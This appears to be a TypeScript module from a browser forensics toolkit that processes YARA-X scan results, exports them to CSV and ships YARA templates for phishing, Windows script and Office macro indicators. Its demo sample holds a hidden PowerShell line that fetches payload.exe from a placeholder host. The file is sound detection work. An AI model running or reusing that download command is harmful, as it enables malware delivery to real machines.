/**
 * Forensics++ (ForensicsPP.com)
 * Local-first browser forensics workbench
 *
 * Copyright (c) 2026 DyNooob. All rights reserved.
 * Author: DyNooob
 * Website: https://www.forensicspp.com
 * Platform: DigiForensics.cn
 * Project: https://github.com/DyNooob/ForensicsPP
 *
 * Forensics++ is an open-source, browser-side toolkit for CTF/MISC,
 * lightweight forensic triage, encoding/decoding, metadata inspection,
 * hashes, archive parsing, and local analysis.
 *
 * Do not use this project for unauthorized access, intrusion,
 * privacy infringement, or unlawful activity.
 *
 * Released under the MIT License.
 * Full source code: https://github.com/DyNooob/ForensicsPP
 */

import { spreadsheetCsvCell } from "../../utils/csv";
import type { YaraBatchRow, YaraRuleDef, YaraRuleResult, YaraScanResult, YaraStringDef, YaraStringHit } from "../../models";
import { hexPreview, previewText } from "../../utils/binary";
import { formatBytes } from "../../utils/files";
import { readYaraRuleDefinitions } from "./ruleSource";

export const MAX_YARA_SAMPLE_BYTES = 32 * 1024 * 1024;
export const MAX_YARA_BATCH_FILES = 25;
export const YARA_ENGINE_MATCH_LIMIT = 16_384;
export const YARA_OFFSET_LIMIT = 200;
const YARA_CONTEXT_LIMIT = 12;

export type YaraSample = { sourceBytes: number; sampleOffset: number };

export type YaraBatchFileResult = YaraBatchRow & {
  scannedBytes: number;
  countIsLowerBound: boolean;
  error?: string;
};

export type YaraXPatternMatch = { offset: number; length: number; xorKey?: number };
export type YaraXPattern = {
  identifier: string;
  kind: string;
  isPrivate: boolean;
  matches: YaraXPatternMatch[];
};
export type YaraXRuleMatch = {
  identifier: string;
  namespace: string;
  isGlobal: boolean;
  isPrivate: boolean;
  tags: string[];
  metadata: Array<{ identifier: string; value: unknown }>;
  patterns: YaraXPattern[];
};
export type YaraXScanOutput = {
  valid: boolean;
  errors?: string[];
  warnings?: string[];
  matches: YaraXRuleMatch[];
};

function hitContext(data: Uint8Array, { offset, length }: YaraXPatternMatch) {
  const start = Math.max(0, offset - 32);
  const end = Math.min(data.length, offset + Math.min(Math.max(1, length), 128) + 48);
  const bytes = data.subarray(start, end);
  return previewText(bytes, 180).replace(/\s+/g, " ").trim() || hexPreview(bytes, 96);
}

function hexOffset(offset: number) {
  return `0x${offset.toString(16).toUpperCase()}`;
}

export function displayYaraPattern(definition: YaraStringDef) {
  if (definition.kind === "hex") return `{ ${definition.pattern} }`;
  if (definition.kind === "regex") return `/${definition.pattern}/${definition.regexFlags ?? ""}`;
  return definition.pattern;
}

const metadataDecoder = new TextDecoder("utf-8", { fatal: true, ignoreBOM: true });

function displayMetadata(value: unknown) {
  if (!Array.isArray(value)) return String(value);
  const bytes = Uint8Array.from(value);
  try {
    return metadataDecoder.decode(bytes);
  } catch {
    return Array.from(bytes, byte => `\\x${byte.toString(16).padStart(2, "0").toUpperCase()}`).join("");
  }
}

function matchedRuleResult(rule: YaraRuleDef, match: YaraXRuleMatch, data: Uint8Array, coverage: YaraScanResult["coverage"]): YaraRuleResult {
  const patternKey = (id: string, kind: string) => `${id}:${kind === "regexp" ? "regex" : kind}`;
  const definitions = new Map<string, YaraStringDef[]>();
  for (const definition of rule.strings) {
    const key = patternKey(definition.id, definition.kind);
    const group = definitions.get(key) ?? [];
    group.push(definition);
    definitions.set(key, group);
  }
  const reported = new Map<string, number>();
  for (const pattern of match.patterns) {
    const key = patternKey(pattern.identifier, pattern.kind);
    reported.set(key, (reported.get(key) ?? 0) + 1);
  }
  const positions = new Map<string, number>();
  const hits: YaraStringHit[] = match.patterns.map((pattern) => {
    const key = patternKey(pattern.identifier, pattern.kind);
    const candidates = definitions.get(key);
    const index = positions.get(key) ?? 0;
    positions.set(key, index + 1);
    // The scanner omits patterns without occurrences, so a lone hit from several anonymous
    // declarations of the same kind cannot be attributed to one of those declarations.
    const definition = candidates?.length === reported.get(key) ? candidates?.[index] : undefined;
    const matches = pattern.matches.slice(0, YARA_OFFSET_LIMIT).map((entry, index) => ({
      offset: entry.offset + coverage.sampleOffset,
      length: entry.length,
      ...(index < YARA_CONTEXT_LIMIT ? { context: hitContext(data, entry) } : {})
    }));
    return {
      id: pattern.identifier,
      pattern: definition ? displayYaraPattern(definition) : pattern.identifier,
      count: pattern.matches.length,
      countIsLowerBound: coverage.countConditionsMayBeLimited && pattern.matches.length >= coverage.engineMatchLimit,
      offsets: matches.map((item) => item.offset),
      matches,
      preview: matches.map((item) => hexOffset(item.offset)).join(", ") || "--",
      contexts: matches.flatMap(item => item.context ? [`${hexOffset(item.offset)}: ${item.context}`] : [])
    };
  });
  return {
    rule: {
      ...rule,
      namespace: match.namespace || rule.namespace,
      tags: match.tags,
      meta: match.metadata.map(item => [item.identifier, displayMetadata(item.value)]),
      ...(match.isPrivate ? { isPrivate: true } : {}),
      ...(match.isGlobal ? { isGlobal: true } : {})
    },
    matched: true,
    score: `${hits.filter(item => item.count > 0).length}/${rule.strings.length || hits.length}`,
    hits,
    condition: rule.condition,
    errors: []
  };
}

function unmatchedRuleResult(rule: YaraRuleDef): YaraRuleResult {
  return {
    rule,
    matched: false,
    score: "—",
    hits: [],
    condition: rule.condition,
    errors: []
  };
}

export function normalizeYaraXScan(
  ruleText: string,
  data: Uint8Array,
  name: string,
  output: YaraXScanOutput,
  compilerWarnings: string[] = [],
  sample: YaraSample = { sourceBytes: data.length, sampleOffset: 0 },
  definitions = readYaraRuleDefinitions(ruleText),
): YaraScanResult {
  if (!output.valid) throw new Error(output.errors?.join("\n") || "YARA-X could not complete the scan.");
  const coverage = {
    ...sample,
    scannedBytes: data.length,
    engineMatchLimit: YARA_ENGINE_MATCH_LIMIT,
    countConditionsMayBeLimited: data.length >= YARA_ENGINE_MATCH_LIMIT
  };
  const definitionByName = new Map(definitions.map((rule) => [rule.name, rule]));
  const matchByName = new Map(output.matches.map((match) => [match.identifier, match]));
  const results = definitions.map((rule) => {
    const match = matchByName.get(rule.name);
    return match ? matchedRuleResult(rule, match, data, coverage) : unmatchedRuleResult(rule);
  });
  for (const match of output.matches) {
    if (definitionByName.has(match.identifier)) continue;
    results.push(matchedRuleResult({
      name: match.identifier,
      namespace: match.namespace || "default",
      tags: match.tags,
      meta: [],
      strings: [],
      condition: "",
      errors: []
    }, match, data, coverage));
  }

  const warnings = [...new Set([...compilerWarnings, ...(output.warnings ?? []), ...(output.errors ?? [])])];
  const matched = results.filter((item) => item.matched);
  const hits = matched.flatMap(item => item.hits);
  const hitCount = hits.reduce((sum, hit) => sum + hit.count, 0);
  return {
    rows: [
      ["Sample", name],
      ["Size", formatBytes(data.length)],
      ["Engine", "YARA-X"],
      ["Rules", String(results.length)],
      ["Matched", String(matched.length)],
      ["Pattern hits", `${hitCount}${hits.some(hit => hit.countIsLowerBound) ? "+" : ""}`],
      ["Warnings", String(warnings.length)]
    ],
    results,
    findings: matched.length
      ? [{ level: "info", title: "YARA rules matched", detail: matched.map((item) => item.rule.name).join(", ") }]
      : [{ level: "info", title: "No YARA rule matched", detail: `${results.length} rule(s) scanned.` }],
    warnings,
    coverage
  };
}

export function yaraHitsToCsv(results: YaraRuleResult[]) {
  return [
    ["rule", "matched", "string_id", "pattern", "count", "offsets", "contexts", "count_is_lower_bound", "retained_offsets"].join(","),
    ...results.flatMap((result) => result.hits.map((hit) => [
      result.rule.name,
      result.matched ? "yes" : "no",
      hit.id,
      /^\s*[=+@-]/.test(hit.pattern) ? `'${hit.pattern}` : hit.pattern,
      hit.count,
      hit.preview,
      hit.contexts.join(" | "),
      hit.countIsLowerBound ? "yes" : "no",
      hit.offsets.length
    ].map(spreadsheetCsvCell).join(",")))
  ].join("\n");
}

export function yaraBatchRowsToCsv(rows: YaraBatchRow[]) {
  const escape = (value: string | number) => {
    const text = String(value);
    return /[",\n\r]/.test(text) ? `"${text.replace(/"/g, "\"\"")}"` : text;
  };
  return [
    ["name", "size_bytes", "matched_rules", "match_count", "string_hits", "warnings"].join(","),
    ...rows.map((row) => [row.name, row.size, row.matchedRules.join("; "), row.matchCount, row.stringHits, row.warnings.join("; ")].map(escape).join(","))
  ].join("\n");
}

export function yaraBatchResultsToCsv(rows: YaraBatchFileResult[]) {
  return [
    "name,size_bytes,scanned_bytes,status,matched_rules,match_count,string_hits,count_is_lower_bound,warnings,error",
    ...rows.map((row) => [
      row.name, row.size, row.scannedBytes, row.error ? "error" : row.matchCount ? "matched" : "unmatched",
      row.matchedRules.join("; "), row.matchCount, row.stringHits, row.countIsLowerBound ? "yes" : "no",
      row.warnings.join("; "), row.error ?? "",
    ].map(spreadsheetCsvCell).join(",")),
  ].join("\n");
}

export const yaraRuleTemplates = [
  {
    id: "phishing",
    label: "Phishing / Credential",
    rule: 'rule phishing_or_credential_clues : phishing credential {\n  meta:\n    author = "Forensics++"\n    description = "Credential and phishing wording, URL, script markers"\n  strings:\n    $password = "password" nocase ascii wide\n    $login = "login" nocase ascii wide\n    $verify = "verify" nocase ascii wide\n    $url = /https?:\\/\\/[^\\s\"\\\']+/ nocase\n    $ps = "powershell" nocase ascii wide\n    $hta = "mshta" nocase ascii wide\n  condition:\n    2 of them\n}'
  },
  {
    id: "windows-script",
    label: "Windows Script",
    rule: 'rule windows_script_execution_clues : windows script {\n  strings:\n    $cmd = "cmd.exe" nocase ascii wide\n    $ps = "powershell" nocase ascii wide\n    $wscript = "wscript" nocase ascii wide\n    $cscript = "cscript" nocase ascii wide\n    $rundll = "rundll32" nocase ascii wide\n    $regsvr = "regsvr32" nocase ascii wide\n    $mz = { 4D 5A }\n  condition:\n    any of them\n}'
  },
  {
    id: "office-macro",
    label: "Office Macro",
    rule: 'rule office_macro_suspicious_strings : office macro {\n  strings:\n    $autoopen = "AutoOpen" nocase ascii wide\n    $documentopen = "Document_Open" nocase ascii wide\n    $shell = "Shell" nocase ascii wide\n    $createobject = "CreateObject" nocase ascii wide\n    $http = "http" nocase ascii wide\n  condition:\n    2 of them\n}'
  }
];

export const defaultYaraSample = [
  "Subject: Account verification required",
  "Please verify your login at https://example-login.test/session",
  "Attached note:",
  "powershell -nop -w hidden -c Invoke-WebRequest http://example.test/payload.exe",
  "password reset token: demo-token-123"
].join("\n");
